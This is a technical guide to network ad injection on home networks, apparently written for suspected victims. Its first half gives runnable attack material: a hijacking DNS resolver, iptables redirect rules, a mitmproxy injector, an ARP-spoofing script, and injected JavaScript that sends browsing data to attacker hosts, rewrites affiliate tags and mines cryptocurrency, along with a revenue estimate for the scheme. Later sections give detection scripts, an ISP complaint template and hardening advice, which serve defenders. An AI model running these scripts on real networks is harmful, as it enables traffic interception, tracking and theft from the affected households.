# HOW NETWORK AD INJECTION ACTUALLY WORKS
# Technical Deep-Dive with Real Examples

## 🎯 THE COMPLETE ATTACK CHAIN

```
┌─────────────────────────────────────────────────────────────┐
│ STEP 1: Attacker Gains Access to Your Router                │
└─────────────────────────────────────────────────────────────┘

Method A: Default Credentials
- Router admin page: http://192.168.1.1
- Default login: admin/admin or admin/password
- Most people never change these!

Method B: WPS PIN Attack
- WPS (WiFi Protected Setup) has known vulnerabilities
- Can be cracked in 4-10 hours with tools like "Reaver"

Method C: Physical Access
- Someone visits your house
- Presses reset button on router
- Reconfigures with their settings

┌─────────────────────────────────────────────────────────────┐
│ STEP 2: Attacker Configures Injection Method                │
└─────────────────────────────────────────────────────────────┘

OPTION A: DNS Hijacking (Easiest)
────────────────────────────────
Router Settings Before:
  Primary DNS: 8.8.8.8 (Google)
  Secondary DNS: 8.8.4.4 (Google)

Router Settings After Attack:
  Primary DNS: 45.xxx.xxx.xxx (Attacker's server)
  Secondary DNS: 8.8.8.8 (backup)

Attacker's DNS server runs modified software that:
1. Resolves most domains normally
2. For HTTP requests, returns IP of their proxy
3. Blocks ad-blocker update domains

Example attacker's DNS server code (Python):
```python
# Simplified DNS server with injection redirect
from dnslib.server import DNSServer, BaseResolver

class InjectorResolver(BaseResolver):
    def resolve(self, request, handler):
        domain = str(request.q.qname)
        
        # Popular sites get redirected to injection proxy
        inject_domains = ['facebook.com', 'youtube.com', 'news.com']
        
        if any(d in domain for d in inject_domains):
            # Return attacker's proxy IP instead
            return DNSRecord(RR(domain, rdata=A("45.xxx.xxx.xxx")))
        else:
            # Normal resolution
            return real_dns_lookup(domain)

# Start malicious DNS server
server = DNSServer(InjectorResolver(), port=53)
server.start()
```

OPTION B: Transparent Proxy (More Advanced)
────────────────────────────────────────────
Router Firewall Rule (iptables):
```bash
# Redirect all HTTP traffic to proxy
iptables -t nat -A PREROUTING -p tcp --dport 80 \
         -j REDIRECT --to-port 8080

# Proxy runs on port 8080 and modifies traffic
```

Attacker's Proxy Server (Python with mitmproxy):
```python
# injection_proxy.py
from mitmproxy import http

class AdInjector:
    def response(self, flow: http.HTTPFlow):
        # Only modify HTML responses
        if "text/html" in flow.response.headers.get("content-type", ""):
            html = flow.response.get_text()
            
            # Inject ad script before </body>
            injection = '''
            <script src="https://attacker-ads.com/inject.js"></script>
            <div id="injected-ad" style="position:fixed;bottom:0;width:100%;z-index:9999;background:#fff;">
                <iframe src="https://ads.example.com/popup" width="100%" height="90"></iframe>
            </div>
            '''
            
            modified = html.replace('</body>', injection + '</body>')
            flow.response.set_text(modified)

addons = [AdInjector()]
```

Run proxy:
```bash
mitmdump -s injection_proxy.py --mode transparent --listen-port 8080
```

OPTION C: ARP Spoofing (Most Sophisticated)
────────────────────────────────────────────
Attacker's device sits on your network and pretends to be the router

Attack Script:
```bash
#!/bin/bash
# arp_spoof_inject.sh

# Enable IP forwarding
echo 1 > /proc/sys/net/ipv4/ip_forward

# Spoof ARP - tell victim that attacker is the router
arpspoof -i wlan0 -t 192.168.1.100 192.168.1.1 &

# Spoof ARP - tell router that attacker is the victim  
arpspoof -i wlan0 -t 192.168.1.1 192.168.1.100 &

# Run injection proxy
mitmproxy --mode transparent --showhost --script inject.py
```

┌─────────────────────────────────────────────────────────────┐
│ STEP 3: The Injection Happens (User browsing)               │
└─────────────────────────────────────────────────────────────┘

NORMAL TRAFFIC FLOW:
┌─────────────┐      ┌────────┐      ┌──────────┐
│ Your PC     │─────▶│ Router │─────▶│ Website  │
│             │◀─────│        │◀─────│          │
└─────────────┘      └────────┘      └──────────┘

HIJACKED TRAFFIC FLOW:
┌─────────────┐      ┌──────────────┐      ┌────────┐      ┌──────────┐
│ Your PC     │─────▶│ Attacker's   │─────▶│ Router │─────▶│ Website  │
│             │      │ Proxy/DNS    │      │        │      │          │
│             │      │ (Modifies    │      │        │      │          │
│             │◀─────│  content!)   │◀─────│        │◀─────│          │
└─────────────┘      └──────────────┘      └────────┘      └──────────┘
                          ↓
                     Injected Ads

REAL EXAMPLE - What You Send:
```http
GET / HTTP/1.1
Host: example.com
User-Agent: Mozilla/5.0
```

What Website Returns (Original):
```html
<!DOCTYPE html>
<html>
<head><title>Example</title></head>
<body>
    <h1>Welcome to Example.com</h1>
    <p>This is the original content</p>
</body>
</html>
```

What You Actually Receive (Modified by Attacker):
```html
<!DOCTYPE html>
<html>
<head>
    <title>Example</title>
    <!-- INJECTED BY ATTACKER -->
    <script src="https://evil-ads.com/track.js"></script>
</head>
<body>
    <h1>Welcome to Example.com</h1>
    <p>This is the original content</p>
    
    <!-- INJECTED BY ATTACKER -->
    <div style="position:fixed;bottom:0;width:100%;height:90px;background:#fff;z-index:9999;border-top:1px solid #ccc;">
        <iframe src="https://ads-network.com/banner?ref=attacker123" 
                width="100%" height="90" frameborder="0"></iframe>
    </div>
    
    <!-- INJECTED BY ATTACKER -->
    <script>
        // Track your browsing
        fetch('https://attacker-server.com/track', {
            method: 'POST',
            body: JSON.stringify({
                url: window.location.href,
                referrer: document.referrer,
                timestamp: new Date().toISOString()
            })
        });
        
        // Pop-under ad (opens behind current window)
        setTimeout(() => {
            window.open('https://ads.example.com/popup', '_blank');
        }, 5000);
    </script>
</body>
</html>
```

┌─────────────────────────────────────────────────────────────┐
│ STEP 4: Attacker Makes Money                                │
└─────────────────────────────────────────────────────────────┘

Revenue Stream 1: Ad Networks
─────────────────────────────
Attacker's injected script:
```javascript
// inject.js on attacker's server
(function() {
    // Insert banner ad
    var ad = document.createElement('div');
    ad.innerHTML = '<iframe src="https://ads.com/banner?publisher=attacker_id"></iframe>';
    document.body.appendChild(ad);
    
    // Attacker's publisher ID earns $2-5 per 1000 views
    // 50 neighbors × 100 page views/day = 5,000 views/day
    // = $10-25 per day = $300-750 per month
})();
```

Revenue Stream 2: Affiliate Hijacking
──────────────────────────────────────
```javascript
// Replace affiliate links with attacker's codes
document.querySelectorAll('a[href*="amazon.com"]').forEach(link => {
    let url = new URL(link.href);
    url.searchParams.set('tag', 'attacker-affiliate-20');
    link.href = url.toString();
});

// Attacker earns 1-10% commission on any purchases
```

Revenue Stream 3: Data Collection
──────────────────────────────────
```javascript
// Track everything
setInterval(() => {
    fetch('https://attacker-data.com/collect', {
        method: 'POST',
        body: JSON.stringify({
            url: location.href,
            searches: document.querySelectorAll('input[type="search"]').values,
            forms: document.forms.length,
            clicks: clickHistory
        })
    });
}, 60000); // Every minute

// This data sold to data brokers: $0.10-1.00 per user/month
```

Revenue Stream 4: Cryptocurrency Mining
────────────────────────────────────────
```javascript
// CoinHive-style browser mining
var miner = new CoinHive.Anonymous('attacker-wallet-id');
miner.start();

// Your CPU mines cryptocurrency for attacker while you browse
// Can earn $1-5 per computer per month
```

┌─────────────────────────────────────────────────────────────┐
│ REAL EARNINGS CALCULATION                                    │
└─────────────────────────────────────────────────────────────┘

Scenario: 30 households in neighborhood
─────────────────────────────────────────

Per Household:
- 2 people browsing
- 2 hours/day each
- 50 HTTP page loads/day (only HTTP can be injected)

Total Daily Traffic:
30 households × 2 people × 50 pages = 3,000 HTTP page loads/day

Revenue Breakdown:
┌────────────────────────┬─────────────┬──────────────┐
│ Revenue Source         │ Rate        │ Monthly      │
├────────────────────────┼─────────────┼──────────────┤
│ Ad Impressions         │ $3/1000     │ $270         │
│ Pop-unders/Pop-ups     │ $5/1000     │ $450         │
│ Affiliate Commissions  │ ~2% convrt  │ $100-500     │
│ Data Selling           │ $0.50/user  │ $30          │
│ Crypto Mining          │ $2/computer │ $60          │
└────────────────────────┴─────────────┴──────────────┘

TOTAL MONTHLY: $910 - $1,310

YEARLY: $10,920 - $15,720

And this is CONSERVATIVE. Sophisticated attackers can earn much more.

┌─────────────────────────────────────────────────────────────┐
│ HOW TO PROVE IT'S HAPPENING                                  │
└─────────────────────────────────────────────────────────────┘

Evidence #1: Compare HTTP Response Sizes
─────────────────────────────────────────
```powershell
# Get page size via your network
$yours = (Invoke-WebRequest "http://example.com").Content.Length

# Get page size via mobile data or VPN
$clean = (Invoke-WebRequest "http://example.com" -Proxy "vpn.server.com").Content.Length

# If yours is 20%+ larger, likely injected
if ($yours -gt ($clean * 1.2)) {
    Write-Host "INJECTION DETECTED!"
}
```

Evidence #2: Look for Unknown Scripts
──────────────────────────────────────
```powershell
$page = Invoke-WebRequest "http://example.com"
$scripts = $page.Content | Select-String '<script.*?src="([^"]*)"' -AllMatches

foreach ($match in $scripts.Matches) {
    $scriptUrl = $match.Groups[1].Value
    # If script is from unknown domain, it's suspicious
    if ($scriptUrl -notmatch 'example.com') {
        Write-Host "SUSPICIOUS SCRIPT: $scriptUrl"
    }
}
```

Evidence #3: Check HTTP Response Headers
─────────────────────────────────────────
```powershell
$response = Invoke-WebRequest "http://example.com"

# Look for proxy evidence
if ($response.Headers.ContainsKey('Via') -or 
    $response.Headers.ContainsKey('X-Forwarded-For') -or
    $response.Headers.ContainsKey('X-Proxy-ID')) {
    Write-Host "PROXY DETECTED!"
    Write-Host "Headers: $($response.Headers | Out-String)"
}
```

Evidence #4: DNS Comparison Test
─────────────────────────────────
```powershell
# Your DNS
$yourDNS = Resolve-DnsName google.com

# Google's DNS
$trustedDNS = Resolve-DnsName google.com -Server 8.8.8.8

# If IPs don't match = DNS hijacking
if ($yourDNS.IPAddress -ne $trustedDNS.IPAddress) {
    Write-Host "DNS HIJACKING DETECTED!"
    Write-Host "Your DNS returned: $($yourDNS.IPAddress)"
    Write-Host "Google DNS returned: $($trustedDNS.IPAddress)"
}
```

┌─────────────────────────────────────────────────────────────┐
│ WHAT TO TELL YOUR ISP                                        │
└─────────────────────────────────────────────────────────────┘

Email Template:
```
Subject: Network Traffic Manipulation - Urgent Security Issue

Dear [ISP Name] Support,

I am experiencing network traffic manipulation on my connection.
I have collected technical evidence showing:

1. HTTP content injection - Ad scripts are being added to web pages
2. [DNS hijacking / Transparent proxy / etc] - [specific finding]
3. Unauthorized modification of my traffic

This appears to be:
□ Compromised router on my end
□ Compromised network equipment by ISP
□ Man-in-the-middle attack on your network
□ Other: _______

Evidence attached:
- Full diagnostic report
- HTTP response samples showing injection
- DNS query comparisons
- Network configuration dumps

This is causing:
- Unwanted advertisements
- Privacy violations (traffic is being monitored)
- Security concerns (malware could be injected)
- Performance degradation

I request:
1. Investigation of this issue
2. Confirmation that ISP equipment is not compromised
3. Assistance in securing my connection
4. Information about legal recourse if this is criminal activity

Please contact me urgently at [your phone] or [your email].

Account Number: [your account #]
Date Detected: [date]

Regards,
[Your Name]
```

┌─────────────────────────────────────────────────────────────┐
│ PREVENTION & PROTECTION                                      │
└─────────────────────────────────────────────────────────────┘

Immediate Actions:
1. ✓ Change router admin password
2. ✓ Change WiFi password
3. ✓ Update router firmware
4. ✓ Disable WPS
5. ✓ Set DNS to 1.1.1.1 (Cloudflare) or 8.8.8.8 (Google)
6. ✓ Enable HTTPS-only mode in browser
7. ✓ Install HTTPS Everywhere extension
8. ✓ Use a VPN for sensitive browsing

Long-term Protection:
- Use WPA3 encryption (or WPA2 minimum)
- Enable router firewall
- Disable remote router management
- Check connected devices regularly
- Monitor data usage for anomalies
- Consider enterprise-grade router with better security

Browser Extensions to Install:
- HTTPS Everywhere (forces HTTPS)
- uBlock Origin (blocks ads and trackers)
- Privacy Badger (blocks tracking)
- Disconnect (blocks invisible tracking)

═══════════════════════════════════════════════════════════════
END OF TECHNICAL GUIDE
═══════════════════════════════════════════════════════════════

Remember: Network traffic interception is ILLEGAL.
If you have evidence, report it to:
- Your ISP
- Local police cyber crime unit
- National cyber crime center
- FCC/FTC (in USA)

Stay safe! 🔒
```
